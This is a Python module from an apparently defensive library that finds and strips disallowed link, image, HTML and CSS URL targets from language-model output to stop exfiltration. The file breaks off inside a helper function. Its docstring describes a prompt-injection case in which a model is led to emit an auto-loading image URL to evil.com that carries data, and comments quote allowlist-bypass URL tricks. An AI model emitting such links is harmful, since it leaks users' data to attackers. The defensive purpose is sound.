"""LLM05 — data exfiltration through links and images in model output.

An injected instruction can make the model write ``![](https://evil.com/?d=...)``.
The chat client loads the image by itself, and the data in the URL is gone
without a click. Links do the same when somebody clicks them.

The defence is not to recognise the attack but to decide where the output may
point: every target has to pass a :class:`~soweak.output.URLAllowlist`.
:class:`MarkdownLinkDetector` reports the targets that don't, and
:func:`link_guard_enforcer` takes them out.

Example::

    from soweak import Pipeline, PolicyBuilder, URLAllowlist
    from soweak.egress import link_guard_enforcer

    allowlist = URLAllowlist(
        schemes=frozenset({"https"}), hosts=frozenset({"docs.example.com"})
    )
    pipeline = Pipeline(
        PolicyBuilder().on_output("links").enforce(link_guard_enforcer(allowlist)).build()
    )

Markdown renderers disagree about edge cases, so when a target can be read in
more than one way every reading has to be allowed. Code blocks are checked like
other text, for the same reason. Relative links and ``#fragments`` always pass.

What this does not do:

* An allowed host that redirects, proxies or records requests still leaks. List
  hosts you control, not ones where anybody can open an account.
* It is not an HTML sanitizer. It looks at the attributes that load or open a
  URL and at the strings and ``url(...)`` in CSS; scripts are not interpreted,
  and an ``<iframe srcdoc>`` is always taken out. If the output is rendered as
  raw HTML, use :func:`~soweak.output.sanitize_html` as well.
* Text that is no link in Markdown is left alone, though some chat clients turn
  it into one: bare e-mail addresses, and domains without ``http://`` or
  ``www.``, such as ``evil.com/x`` or ``//evil.com``.
* Between a missed link and a removed one it chooses the second, so an unusual
  but harmless text can lose a URL: a URL in an example, or ``[key]: //host``
  in a log.
"""

from __future__ import annotations

import html
import re
import unicodedata
import urllib.parse
from bisect import bisect_right
from collections import Counter
from collections.abc import Iterable, Iterator
from dataclasses import dataclass
from functools import lru_cache

from soweak.core.detector import Detector, Signal
from soweak.core.types import Boundary, Context, OwaspCategory, Payload, Severity
from soweak.enforcers import TransformEnforcer
from soweak.output import URLAllowlist

#: What replaces a link whose text is the URL itself.
LINK_REMOVED = "[link removed]"

# ---------------------------------------------------------------------------
# Is one target allowed?
# ---------------------------------------------------------------------------

# Only these end a target. Other Unicode spaces can be part of a URL, and
# reading the longer target is the strict choice.
_WS = r"[ \t\r\n\f\v]"
#: What ends a target. A vertical tab doesn't for every engine: "https://ok.com\v@evil.com".
_END_WS = r"[ \t\r\n\f]"
_ENTITY = (
    r"&(?:#0*\d{1,7}(?!\d);?|#[xX]0*[0-9a-fA-F]{1,6}(?![0-9a-fA-F]);?|[A-Za-z][A-Za-z0-9]{1,31};?)"
)
_ENTITIES = re.compile(_ENTITY)
_ENTITIES_AND_ESCAPES = re.compile(r"\\[!-/:-@\[-`{-~]|" + _ENTITY)

_SCHEME = re.compile(r"([A-Za-z][A-Za-z0-9+.\-]*):")
#: Browsers read "https:evil.com" and "https:\\evil.com" as "https://evil.com".
_WEB_SCHEMES = frozenset({"http", "https", "ftp", "ws", "wss"})
_KNOWN_SCHEMES = _WEB_SCHEMES | {
    "blob",
    "data",
    "file",
    "javascript",
    "mailto",
    "sms",
    "tel",
    "vbscript",
}
_AUTHORITY = re.compile(
    r"(?:[^@]*@)?(?:[\w\-]+(?:\.[\w\-]+)*\.?|\[[0-9a-fA-F:.]+\])(?::\d*)?",
)
_C0_AND_SPACE = "".join(map(chr, range(33)))

#: No scheme and no host can follow a beginning like this.
_RELATIVE = re.compile(r"/?[\w+.\-]*[^\w+.\-:/\\&\s\x00-\x1f]")
#: A target is judged by its beginning, so that many overlapping targets stay
#: cheap. If this much text doesn't settle where it points, it is refused.
_HEAD = 512
#: Half an escape or character reference at the end of that beginning.
_PARTIAL = re.compile(r"(?:\\|&[^\s;&]*)\Z")
#: After this no scheme and no host can follow.
_SETTLED = re.compile(r"/[^/]|[\w+.\-]+[^\w+.\-]|[^\w+.\-/]")


def _decode(match: re.Match[str]) -> str:
    """The character behind one backslash escape or HTML character reference."""
    ref = match.group()
    # Leading zeros can make one as long as the text: don't keep those.
    return _character(ref) if len(ref) <= 40 else _character.__wrapped__(ref)


@lru_cache(maxsize=1024)
def _character(ref: str) -> str:
    if ref[0] == "\\":
        return ref[1]
    if ref[1] == "#":
        digits = ref[2:].rstrip(";")
        # Not html.unescape(ref): int() refuses very long runs of digits.
        value = int(digits[1:].lstrip("0") or "0", 16) if digits[0] in "xX" else None
        ref = f"&#{value if value is not None else int(digits.lstrip('0') or '0')};"
    return html.unescape(ref)


def _allowed(
    text: str,
    start: int,
    end: int,
    allowlist: URLAllowlist,
    markdown: bool = True,
    cut: bool = False,
) -> bool:
    """True if ``text[start:end]`` is relative or allowed, however it is read.

    With ``cut`` there is more of it.
    """
    if _RELATIVE.match(text, start, end):
        return True
    head = text[start : min(end, start + _HEAD)]
    cut = cut or end - start > _HEAD
    if cut:
        head = _PARTIAL.sub("", head)
    readings = {_ENTITIES.sub(_decode, head)}
    if markdown:
        readings |= {head, _ENTITIES_AND_ESCAPES.sub(_decode, head)}
    return all(_reading_allowed(r, allowlist, cut) for r in readings)


def _reading_allowed(url: str, allowlist: URLAllowlist, cut: bool) -> bool:
    # What a browser does before it parses a URL.
    url = re.sub(r"[\t\r\n]", "", url).strip(_C0_AND_SPACE).strip()
    scheme = _SCHEME.match(url)
    if scheme and scheme.group(1).lower() not in _WEB_SCHEMES:
        return _is_safe(allowlist, url)
    rest = url[scheme.end() :] if scheme else url
    rest = rest.replace("\\", "/")
    if not scheme and not rest.startswith("//"):
        return not cut or _SETTLED.match(rest) is not None
    rest = rest.lstrip("/")
    if not rest and not scheme:
        return not cut
    authority, *path = re.split(r"[/?#]", rest, maxsplit=1)
    if cut and not path:
        return False  # "https://ok.com", a lot of padding, "@evil.com"
    # An odd character in the host is where URL parsers start to disagree.
    if not _AUTHORITY.fullmatch(authority):
        return False
    schemes = (scheme.group(1),) if scheme else ("https", "http")
    return any(_is_safe(allowlist, f"{s}://{rest}") for s in schemes)


def _is_safe(allowlist: URLAllowlist, url: str) -> bool:
    try:
        return allowlist.is_safe(url)
    except ValueError:
        return False


def _css_allowed(value: str, allowlist: URLAllowlist) -> bool:
    """True if a string or ``url(...)`` in CSS is no URL, or an allowed one.

    A URL needs no CSS escapes, and they can hide where it leads or where the
    string ends. So a value with one passes only if nothing in it can make a URL.
    """
    value = value.strip("\"'")
    if any("\\" in reading for reading in (value, _ENTITIES.sub(_decode, value))):
        value = _CSS_ESCAPE.sub(_css_character, _ENTITIES.sub(_decode, value))
        return not any(char in value for char in ":/\\")
    return _allowed(value, 0, len(value), allowlist)


def _css_character(match: re.Match[str]) -> str:
    if match.group(1):
        return chr(min(int(match.group(1), 16), 0x10FFFF))
    return match.group()[1:].strip("\r\n\f")


def _is_opaque(text: str, start: int, end: int) -> bool:
    """True for ``word:rest``, which is more often a log line than a link."""
    scheme = _SCHEME.match(_ENTITIES_AND_ESCAPES.sub(_decode, text[start : min(end, start + 64)]))
    return scheme is not None and scheme.group(1).lower() not in _WEB_SCHEMES


# ---------------------------------------------------------------------------
# Finding targets
# ---------------------------------------------------------------------------


_Edit = tuple[int, int, str]  # replace text[start:end] with the string


@dataclass
class _Tag:
    start: int
    end: int
    name: str
    valid: bool


@dataclass
class _Finding:
    """A disallowed target, and the edits that take it out."""

    start: int
    end: int
    kind: str
    loads: bool  # fetched by the renderer itself, without a click
    edits: list[_Edit]
    tag: _Tag | None = None  # the HTML tag that is removed with it


@dataclass
class _Inline:
    """The ``](target`` of an inline link or image."""

    close: int  # position of the "]"
    start: int
    end: int


_TOKEN = re.compile(rf"\\[\s\S]|\]\({_WS}*|[\[\]()]|{_END_WS}+")
_ANGLE = re.compile(r"<((?:[^<>\r\n\\]|\\.)*)>")
_TITLE = r"""(?:"(?:[^"\\]|\\[\s\S])*"|'(?:[^'\\]|\\[\s\S])*'|\((?:[^()\\]|\\[\s\S])*\))"""
_PLAIN_START = re.compile(r"\]\([ \t]*<?")
_LINK_END = re.compile(rf"(?:{_WS}+{_TITLE})?{_WS}*\)")
_DEFINITION_GAP = re.compile(r"[ \t\f\v]*(?:\r\n?|\n)?[ \t\f\v>]*")
_DEFINITION_END = re.compile(rf"(?:{_WS}+{_TITLE})?[ \t]*(?=[\r\n]|\Z)")
_LINE_PREFIX = re.compile(r"(?:\A|[\r\n])[ \t>*+\-\d.)]*\Z")
_SPACE = re.compile(_END_WS)
#: Comments and the like: Python-Markdown takes them out before it looks for links.
_COMMENT = re.compile(r"<[!?]")
#: It also reads code and other links in a target, and keeps only their text.
_NESTED = re.compile(
    r"""\]\[[^\[\]]*\]|\]\((?:[^()'"]|"[^"()]*"|'[^'()]*'|\([^()'"]*\))*\)"""
    r"""|\s*`\s*|[\[\t\r\n]|\](?!\()"""
)
_CODE = re.compile(r"(?<!`)(`+)(?!`)(.+?)(?<!`)\1(?!`)", re.DOTALL)
_BRACKETS = re.compile(r"\[(?:[^\[\]]|\[[^\[\]]*\])*\]")
_NESTED_END = re.compile(r"(?<!\\)[ )]")
_UNCLOSED = re.compile(r"[`\[]")
_CLOSING_PAREN = re.compile(r"\)")
#: Some renderers allow spaces, and "https://ok.com @evil.com" goes to evil.com.
_SPACED_USERINFO = re.compile(r"\s*(?:[A-Za-z][A-Za-z0-9+.\-]*:)?[/\\]{2}[^/\\?#]*@")

_AUTOLINK = re.compile(r"<([A-Za-z][A-Za-z0-9+.\-]{1,31}):([^<>]*)>")

_ATTRIBUTE = re.compile(
    r"""(?<=[\s"'/{:])(src|href|srcset|imagesrcset|poster|background|data|action"""
    r"""|formaction|ping|cite|longdesc|lowsrc|dynsrc|attributionsrc|content|manifest|style"""
    # Without quotes a value stops behind a "<", where the next tag may start.
    r"""|srcdoc)\s*=\s*("[^"]*"|'[^']*'|["'][^>]*|[^ \t\r\n\f<>]*<|[^ \t\r\n\f<>]+)""",
    re.IGNORECASE,
)
#: "0; url=x". Browsers also take "0;x" and "0 x".
_REFRESH = re.compile(r"\s*[\d.]+\s*[;,]?\s*(?:url\s*=\s*)?['\"]?", re.IGNORECASE)
_REFRESH_URL = re.compile(r"url\s*=\s*['\"]?", re.IGNORECASE)
#: These can change the href of the element around them.
_ANIMATION = re.compile(r"<(?:set|animate\w*)(?=[\s/])", re.IGNORECASE)
_HREF = re.compile("href|&", re.IGNORECASE)
#: "url(" can be written with escapes too: "\75 rl(", "u\rl(".
_CSS_WS = r"(?:\r\n|[ \t\r\n\f])?"
_CSS_URL = re.compile(
    rf"(?<!\w)(?:\\?u|\\0{{0,4}}[57]5{_CSS_WS})(?:\\?r|\\0{{0,4}}[57]2{_CSS_WS})"
    rf"(?:\\?l|\\0{{0,4}}[46]c{_CSS_WS})\(\s*"
    rf"""("[^"]*"|'[^']*'|(?:\\[0-9a-f]{{1,6}}{_CSS_WS}|\\[^\r\n\f]|[^() \t\r\n\f\\])*)""",
    re.IGNORECASE,
)
#: In CSS a string can be a URL: "@import '...'", "image-set('...')".
_CSS_STRING = re.compile(r"""("[^"]*(?:"|\Z)|'[^']*(?:'|\Z))""")
_CSS_ESCAPE = re.compile(rf"\\(?:([0-9a-fA-F]{{1,6}}){_CSS_WS}|\r\n|[\s\S]|\Z)")
_STYLE_BLOCK = re.compile(
    r"<style(?![\w\-])([\s\S]*?)(?:</style(?=[ \t\r\n\f/>]|\Z)|\Z)", re.IGNORECASE
)
#: Not in CSS, but gone once Markdown has been read. "<https:...>" leaves its URL.
_MARKDOWN = re.compile(
    r"\]\[[^\[\]]*\]|<(?![A-Za-z][A-Za-z0-9+.\-]*:)[^<>]*>"
    r"|(?<!\s)\s+`\s*|`\s*|[*~\[\]<>!]|(?<![^\W_])_|_(?![^\W_])"
)
#: In these a <style> can hold comments, tags and character references.
_FOREIGN = re.compile(r"<(?:svg|math)", re.IGNORECASE)
_MARKUP = re.compile(r"<(?=[A-Za-z!/?])|" + _ENTITY)
#: Where attributes can be: in a tag, or in "{...}" after an image.
_ATTRIBUTES = re.compile(r"<[A-Za-z]|\{")
_TAG_START = re.compile(r"<([A-Za-z][^\s/<>\"'=]*)")
#: What CommonMark accepts as a tag. Anything else is text to it.
_HTML_TAG = re.compile(
    r"""<(?:[A-Za-z][A-Za-z0-9\-]*(?:\s+[A-Za-z_:][\w.:\-]*(?:\s*=\s*"""
    r"""(?:[^\s"'=<>`]+|'[^']*'|"[^"]*"))?)*\s*/?|/[A-Za-z][A-Za-z0-9\-]*\s*)>""",
    re.ASCII,
)
_TAG_CLOSE = re.compile(r"</([A-Za-z][^\s/<>]*)[^<>]*>")
_TAG_SYNTAX = re.compile("[<>\"']")
#: Attributes that wait for a click; every other one loads by itself.
_CLICK_ATTRIBUTES = frozenset({"action", "formaction", "ping", "cite", "longdesc"})
_LINKS = ("a", "area")
#: Attributes whose character references are resolved before they are split.
_DECODED = frozenset({"content", "imagesrcset", "ping", "srcset"})
#: Attributes whose value is more than one URL.
_LONGER = _DECODED | {"style"}
#: The white space of HTML. Any other kind is part of the URL around it.
_HTML_WS = re.compile(r"[ \t\r\n\f]+")
#: Tags that fetch their ``href``.
_HREF_LOADS = frozenset({"base", "feimage", "image", "link", "script", "use"})

_BARE = re.compile(
    r"(https?|ftp)://"
    r"|(?<![\w:/\\.])//(?=(?:[^\s/?#<>@]*@)?[\w\-]+(?:\.[\w\-]+)+(?::\d+)?[/?#])"
    r"|(?<![^\W_])www\.(?=\w)",
    re.IGNORECASE,
)
_BARE_AUTHORITY = re.compile(rf"[^ \t\r\n\f/?#\\]{{0,{_HEAD}}}")
_BARE_HOST = re.compile(r"([\w\-]+(?:\.[\w\-]+)*|\[[0-9a-fA-F:.]+\])(:\d+)?")
_BARE_STOP = re.compile(r"[ \t\r\n\f<>\"`|]")
_BARE_DELIMITER = re.compile(r"[ \t\r\n\f<>\"`|()\[\]]")
_MORE_HOST = re.compile(r"[.\u3002][\w\-]{2,}(?![\w\-(])")
_NOT_IN_HOST = re.compile(r"[:<>|^\[\]]")
#: Linkifiers skip a URL that starts in the middle of a word.
_WORD = re.compile(r"[\w+.\-\\]")
#: After these, a second URL is still part of the first ("?next=https://...").
_INSIDE_URL = re.compile(r"[A-Za-z0-9_=/&?#:%+\-.~@$!,;]")
#: At any other character some linkifier ends the first URL.
_OUTSIDE_URL = re.compile(r"[^A-Za-z0-9_=/&?#:%+\-.~@$!,;]")


class _Scanner:
    """Finds every target in one text.

    Each kind of target is looked for over the whole text on its own, rather
    than by parsing the document: that way a stray quote or bracket, which
    renderers treat differently, can't hide what follows it.
    """

    def __init__(self, text: str, allowlist: URLAllowlist) -> None:
        self.text = text
        self.allowlist = allowlist
        self.findings: list[_Finding] = []
        self._bad: list[tuple[int, int]] = []
        # Allowed targets of well-formed links and tags: a URL inside one of
        # them ("?next=https://...") is part of it.
        self._good: list[tuple[int, int]] = []
        self._in_tag: set[int] = set()  # where such targets in tags start
        self._values: list[tuple[int, int]] = []  # allowed values with more than one URL

        self._opens: dict[int, int] = {}  # "]" -> its "["
        self._maybe_image: set[int] = set()  # "]" that could close an image
        self._labels: list[tuple[int, int]] = []  # brackets without brackets inside
        self._inline: list[_Inline] = []
        self._loads_after = len(text)

        self._read_brackets()
        links = self._inline_links()
        self._references(links)
        self._autolinks()
        self._html()
        self._bare_urls()
        self.findings.sort(key=lambda f: (f.start, f.end))
        for finding in self.findings:
            finding.loads = finding.loads or finding.start > self._loads_after

    def _note(self, start: int, end: int, ok: bool, well_formed: bool = False) -> bool:
        if not ok:
            self._bad.append((start, end))
        elif well_formed:
            self._good.append((start, end))
        return ok

    # --- Markdown ------------------------------------------------------------

    def _read_brackets(self) -> None:
        """Match brackets and parentheses in one pass."""
        text = self.text
        opened: list[tuple[int, bool]] = []
        images = 0  # how many of ``opened`` start an image
        last_open = -1  # the last bracket, if it was a "["
        parens: list[_Inline | None] = []

        def end_targets(pos: int) -> None:
            for inline in parens:
                if inline is not None:
                    inline.end = pos
            parens.clear()

        for match in _TOKEN.finditer(text):
            token, pos = match.group(), match.start()
            first = token[0]
            if first == "\\":
                continue
            if first == "[":
                is_image = text[pos - 1 : pos] == "!"
                opened.append((pos, is_image))
                images += is_image
                last_open = pos
            elif first == "]":
                if images or not opened:
                    self._maybe_image.add(pos)
                if opened:
                    start, was_image = opened.pop()
                    images -= was_image
                    self._opens[pos] = start
                    if start == last_open:
                        self._labels.append((start, pos))
                last_open = -1
                if len(token) > 1:
                    if len(token) > 2:
                        end_targets(pos + 2)
                    inline = _Inline(pos, match.end(), len(text))
                    self._inline.append(inline)
                    parens.append(inline)
            elif first == "(":
                parens.append(None)
            elif first == ")":
                if parens and (target := parens.pop()) is not None:
                    target.end = pos
            else:
                end_targets(pos)
                if token.count("\n") > 1 or token.count("\r") > 1:
                    opened.clear()  # a link can't span paragraphs
                    images = 0

    def _target_at(self, start: int, end: int) -> tuple[int, int, int]:
        """(start, end, end including brackets) of the target at ``start``."""
        if self._has_comment(start, end):
            return start, end, end
        if self.text[start : start + 1] == "<":
            if angle := _ANGLE.match(self.text, start):
                return angle.start(1), angle.end(1), angle.end()
            # Python-Markdown drops every "<" in front, and every ">" behind.
            after = end
            while start < end and self.text[start] == "<":
                start += 1
            while start < end and self.text[end - 1] == ">":
                end -= 1
            return start, end, after
        return start, end, end

    def _has_comment(self, start: int, end: int) -> bool:
        return _COMMENT.search(self.text, start, min(end, start + _HEAD)) is not None

    def _target_allowed(self, start: int, end: int) -> bool:
        if self._has_comment(start, end):
            return False
        return _allowed(self.text, start, end, self.allowlist)

    def _nested_allowed(self, start: int, end: int) -> bool:
        """Judge a target by what is left when the Markdown in it is read first."""
        text = self.text
        window = _HEAD // 2
        if not any(char in text[start : min(end, start + window)] for char in "`[]"):
            return True
        cut = len(text) > start + window
        head = text[start : start + window]
        for pattern in (_CODE, _BRACKETS):  # what is inside doesn't end the target
            head = pattern.sub(lambda m: _NESTED_END.sub(r"\\\g<0>", m.group()), head)
        masked = head
        for pattern in (_CODE, _BRACKETS):
            masked = pattern.sub(lambda m: "x" * len(m.group()), masked)
        first = _NESTED_END.search(masked)
        unclosed = _UNCLOSED.search(masked, 0, first.start() if first else len(masked))
        if unclosed:  # it may end after what is looked at here
            head, cut = head[: unclosed.start()], True
        flat = _NESTED.sub("", head)
        target = _NESTED_END.split(flat, maxsplit=1)[0]
        cut = cut and target == flat
        return "](" not in target and _allowed(target, 0, len(target), self.allowlist, cut=cut)

    def _inline_links(self) -> set[int]:
        """Check ``](target)``. Returns the "]" of every well-formed link."""
        text = self.text
        links = set()
        paren = _Next(_CLOSING_PAREN, text)
        for inline in self._inline:
            start, end, after = self._target_at(inline.start, inline.end)
            closing = _LINK_END.match(text, after)
            opened = self._opens.get(inline.close)
            if closing and opened is not None:
                links.add(inline.close)
            ok = self._target_allowed(start, end) and self._nested_allowed(start, end)
            if ok and not closing:
                limit = paren.after(end)
                spaced = text[start : min(limit, start + _HEAD)]
                if limit > start + _HEAD:
                    spaced += "@"  # it may still come
                if "@" in spaced or "&" in spaced:
                    spaced = _ENTITIES_AND_ESCAPES.sub(_decode, spaced)
                    ok = not _SPACED_USERINFO.match(spaced)
            # Behind a line break or "<<" it may be no target but text, with URLs in it.
            plain = _PLAIN_START.fullmatch(text, inline.close, start) is not None
            if self._note(start, end, ok, plain and inline.close in links):
                continue
            image = opened is not None and text[opened - 1 : opened] == "!"
            if not closing or opened is None:
                edits = [(start, end, "#")]
            elif image:
                edits = [(opened - 1, closing.end(), "")]
            else:
                edits = [(opened, opened + 1, ""), (inline.close, closing.end(), "")]
            image = image or inline.close in self._maybe_image
            self._add(start, end, "image" if image else "link", image, edits)
        return links

    def _references(self, links: set[int]) -> None:
        text = self.text
        defined: set[str] = set()
        bad: set[str] = set()
        definitions: set[int] = set()
        space = _Next(_SPACE, text)
        for opened, close in self._labels:
            if text[close + 1 : close + 2] != ":":
                continue
            gap = _DEFINITION_GAP.match(text, close + 2)
            begin = gap.end() if gap else close + 2
            start, end, after = self._target_at(begin, space.after(begin))
            closing = _DEFINITION_END.match(text, after)
            starts_line = _LINE_PREFIX.search(text[max(0, opened - 64) : opened])
            well_formed = closing is not None and starts_line is not None and start < end
            if well_formed:
                definitions.add(close)
                defined.add(_label(text[opened + 1 : close]))
            elif _is_opaque(text, start, end):
                continue
            if self._note(start, end, self._target_allowed(start, end)):
                continue
            definitions.add(close)
            bad.add(_label(text[opened + 1 : close]))
            edit = (opened, closing.end(), "") if well_formed and closing else (start, end, "#")
            self._add(start, end, "definition", False, [edit])
        if bad:
            self._reference_uses(links, defined, bad, definitions)

    def _reference_uses(
        self, links: set[int], defined: set[str], bad: set[str], definitions: set[int]
    ) -> None:
        """Report ``[text][label]``, ``[label][]`` and ``[label]``."""
        text = self.text
        closes = dict(self._labels)
        for opened, close in self._labels:
            if close in definitions and text[opened - 1 : opened] != "!":
                continue  # but "![a]: b" is an image, and then the text ": b"
            if close in links and text[opened - 1 : opened] != "]":  # but "[a][b](c)" can use b
                continue
            if _label(text[opened + 1 : close]) not in bad:
                continue
            end = close + 1
            following = closes.get(close + 1)
            if following is not None:
                label = _label(text[close + 2 : following])
                if not label:
                    end = following + 1
                elif label in defined | bad and text[opened - 1 : opened] not in ("!", "]"):
                    continue  # this is the text of the reference after it
            start, text_end = opened, close
            if opened - 1 in self._opens:
                start, text_end = self._opens[opened - 1], opened - 1
            image = text[start - 1 : start] == "!"
            if image:
                start -= 1
                edits = [(start, end, "")]
            else:
                edits = [(start, start + 1, ""), (text_end, end, "")]
            image = image or text_end in self._maybe_image
            self._add(start, end, "image" if image else "link", image, edits)

    def _autolinks(self) -> None:
        text = self.text
        inline = {start for start, _ in self._good + self._bad}  # "](<https://...>)"
        for match in _AUTOLINK.finditer(text):
            # "<std::string>", "<soap:Body>" and "<file: name>" are not links.
            scheme, rest = match.groups()
            known = scheme.lower() in _KNOWN_SCHEMES and not _SPACE.search(rest)
            if not known and not rest.startswith("//"):
                continue
            start, end = match.start() + 1, match.end() - 1
            if start in inline:
                continue
            if not self._note(start, end, _allowed(text, start, end, self.allowlist)):
                edits = [(match.start(), match.end(), LINK_REMOVED)]
                self._add(start, end, "autolink", False, edits)

    # --- HTML ----------------------------------------------------------------

    def _html(self) -> None:
        text = self.text
        bad: list[int] = []
        for match in _overlapping(_CSS_URL, text, 1):
            start, end = match.span(1)
            if not self._note(start, end, _css_allowed(match.group(1), self.allowlist)):
                self._add(start, end, "html", True, [(start, end, "#")])
                bad.append(start)

        foreign = _FOREIGN.search(text) is not None
        for block in _STYLE_BLOCK.finditer(text):
            first_bad = bisect_right(bad, block.start())
            clean = first_bad == len(bad) or bad[first_bad] >= block.end()
            for match in _overlapping(_CSS_STRING, block.group(), 1):
                start, end = (block.start() + pos for pos in match.span(1))
                start, end = start + 1, end - (text[end - 1] == text[start] and end - start > 1)
                if not self._note(start, end, _css_allowed(match.group(1), self.allowlist)):
                    self._add(start, end, "html", True, [(start, end, "#")])
                    clean = False
            if clean and not self._css_text_allowed(block.group(1)):
                self._add(*block.span(), "html", True, [(*block.span(1), ">")])
            elif foreign:
                # Without markup, what is left is what was checked above.
                markup = _MARKUP.finditer(text, *block.span(1))
                if edits := [(m.start(), m.end(), "") for m in markup]:
                    self._add(*block.span(), "html", True, edits)

        first = _ATTRIBUTES.search(text)
        if first is None:
            return
        tags, broken = _tags(text)
        for match in _overlapping(_ATTRIBUTE, text, 2, first.end()):
            start, end = match.span(2)
            quote = text[start] if text[start] in "\"'" else ""
            if quote:
                start += 1
                end -= end > start and text[end - 1] == quote
            name = match.group(1).lower()
            urls = self._attribute_urls(name, text[start:end])
            if not urls and name not in ("content", "srcdoc", "style"):
                continue
            if name == "style":
                cut = not quote and text[end - 1] == "<"  # there may be more of it
                ok = not cut and all(_css_allowed(u, self.allowlist) for u in urls)
            else:
                # "srcdoc" holds a whole document: it isn't searched, it always goes.
                ok = name != "srcdoc" and all(
                    _allowed(u, 0, len(u), self.allowlist, name in _DECODED) for u in urls
                )
            i = bisect_right(tags, match.start(), key=lambda t: t.start) - 1
            tag = tags[i] if i >= 0 and match.start() < tags[i].end else None
            in_tag = tag is not None and tag.valid and text[tag.start - 1 : tag.start] != "\\"
            if in_tag and ok and (name in _LONGER or not quote):
                self._values.append((start, end))  # shown as text, it can hold other URLs
                continue
            if self._note(start, end, ok, in_tag):
                if in_tag:
                    self._in_tag.add(start)
                continue
            click = name in _CLICK_ATTRIBUTES or (
                name == "href" and tag is not None and tag.name in _LINKS
            )
            edit = (tag.start, tag.end, "") if tag else (start, end, "" if quote else '""')
            self._add(start, end, "html", not click, [edit], tag)
        if _HREF.search(text):
            ends = {t.start: t.end for t in tags}
            for match in _ANIMATION.finditer(text):
                start = match.start()
                tag_end = ends.get(start)
                if tag_end is None:  # unfinished: it can still become one
                    self._add(start, match.end(), "html", True, [(start, start + 1, "")])
                elif "href" in _ENTITIES.sub(_decode, text[start:tag_end]).lower():
                    self._add(start, tag_end, "html", True, [(start, tag_end, "")])
        # After an unfinished "<link", the next link's href can end up in that tag.
        self._loads_after = broken

    def _css_text_allowed(self, css: str) -> bool:
        """Judge the CSS as what is left of it when it is read as Markdown first.

        That happens to a ``<style>`` in a paragraph. Most engines leave tags in
        the CSS, which break it, but rehype-raw leaves the bare text.
        """
        if "](" in css:
            return False
        flat = _ENTITIES.sub(_decode, _MARKDOWN.sub("", css))
        return all(_css_allowed(value, self.allowlist) for value in _css_values(flat))

    @staticmethod
    def _attribute_urls(name: str, value: str) -> list[str]:
        if name in ("srcset", "imagesrcset"):
            value = _ENTITIES.sub(_decode, value)
            # "a.png,b.png" is one URL for a browser, but not for everyone.
            return re.split(r"[\s,]+", value) + [u.strip(",") for u in _HTML_WS.split(value)]
        if name == "ping":
            return _HTML_WS.split(_ENTITIES.sub(_decode, value))
        if name == "content":  # <meta http-equiv="refresh" content="0; url=...">
            value = _ENTITIES.sub(_decode, value)
            refresh = _REFRESH.match(value)
            return ([value[refresh.end() :]] if refresh else []) + _REFRESH_URL.split(value)[1:]
        if name == "style":
            css = _ENTITIES.sub(_decode, value)
            # As it is written, url(...) is looked for in the whole text.
            return list(_css_values(css, _CSS_STRING) if css == value else _css_values(css))
        if name == "srcdoc":
            return []
        return [value]

    # --- bare URLs -----------------------------------------------------------

    def _bare_urls(self) -> None:
        """Find what a linkifier would turn into a link.

        Some of them look at the text after character references and escapes
        have been resolved, so this does too.
        """
        view, offsets = _resolved(self.text)
        good, bad = _Cover(self._good), _Cover(self._bad)
        values = _Cover(self._values)
        outside = _Next(_OUTSIDE_URL, view)
        for match in _BARE.finditer(view):
            at = match.start()
            start = offsets[at] if offsets else at
            www = match.group().lower() == "www."
            before = view[at - 1 : at]
            in_tag = start in self._in_tag
            if bad.covers(start):
                continue
            if not in_tag and good.covers(start) and _INSIDE_URL.match(before):
                continue
            in_tag = in_tag or values.covers(start)
            # The target of a link is looked at again: the "](" in front of it
            # may belong to something else, and then this is a URL in the text.
            host_at = at if www else match.end()
            host_end = self._bare_host(view, host_at, match.group(1), in_tag)
            if offsets and host_end is not None and (raw := _BARE.match(self.text, start)):
                # Other linkifiers look at the text as it is written.
                raw_at = start if raw.group().lower() == "www." else raw.end()
                if self._bare_host(self.text, raw_at, raw.group(1), in_tag) is None:
                    host_end = None
            if host_end is None:
                end = _bare_end(view, at)
                end = offsets[end] if offsets else end
                bad.add(start, end)
                self._add(start, end, "url", False, [(start, end, LINK_REMOVED)])
                continue
            if view[host_end : host_end + 1] in ("/", "?", "#") and not _WORD.match(before):
                host_end = outside.after(host_end)
            good.add(start, offsets[host_end] if offsets else host_end)

    def _bare_host(self, view: str, at: int, scheme: str | None, in_tag: bool) -> int | None:
        """The end of the host at ``at`` if it is allowed."""
        found = _BARE_AUTHORITY.match(view, at)
        authority = found.group() if found else ""
        if in_tag:
            authority = _TAG_SYNTAX.split(authority, maxsplit=1)[0]
        match = _BARE_HOST.match(authority)
        if match is None or len(authority) == _HEAD:
            return None
        host, port = match.group(1), match.group(2) or ""
        if not port:
            host = host.rstrip("_-")
        # A linkifier may read on: 'https://ok.com"@evil.com', "https://ok.com'.evil.com".
        rest = authority[len(host) + len(port) :]
        if (tag := rest.find("<")) >= 0 and _HTML_TAG.match(
            view, at + len(authority) - len(rest) + tag
        ):
            rest = rest[:tag]
        rest = unicodedata.normalize("NFKC", urllib.parse.unquote(rest))
        if "@" in rest or _MORE_HOST.search(_NOT_IN_HOST.split(rest)[0]):
            return None
        schemes = (scheme,) if scheme else ("https", "http")
        if any(_is_safe(self.allowlist, f"{s}://{host}{port}/") for s in schemes):
            return at + len(host) + len(port)
        return None

    # --- results -------------------------------------------------------------

    def _add(
        self,
        start: int,
        end: int,
        kind: str,
        loads: bool,
        edits: list[_Edit],
        tag: _Tag | None = None,
    ) -> None:
        self.findings.append(_Finding(start, end, kind, loads, edits, tag))


class _Next:
    """The next match of a pattern, for positions asked in ascending order."""

    def __init__(self, pattern: re.Pattern[str], text: str) -> None:
        self._pattern, self._text = pattern, text
        self._from, self._found = 0, -1

    def after(self, pos: int) -> int:
        if not self._from <= pos <= self._found:
            match = self._pattern.search(self._text, pos)
            self._from, self._found = pos, match.start() if match else len(self._text)
        return self._found


class _Cover:
    """Whether a position lies in one of the spans, asked in ascending order."""

    def __init__(self, spans: list[tuple[int, int]]) -> None:
        self._spans = sorted(spans)
        self._next = 0
        self._end = 0

    def add(self, start: int, end: int) -> None:
        self._end = max(self._end, end)

    def covers(self, pos: int) -> bool:
        while self._next < len(self._spans) and self._spans[self._next][0] <= pos:
            self._end = max(self._end, self._spans[self._next][1])
            self._next += 1
        return pos < self._end


def _overlapping(
    pattern: re.Pattern[str], text: str, group: int, pos: int = 0
) -> Iterator[re.Match[str]]:
    """Like ``finditer``, but also looks inside values in quotes.

    What looks like one long quoted value may be the end of one tag and the
    start of the next, and "url(a{b:url(//c)" may hold a second ``url(...)``.
    """
    while match := pattern.search(text, pos):
        yield match
        start = match.start(group)
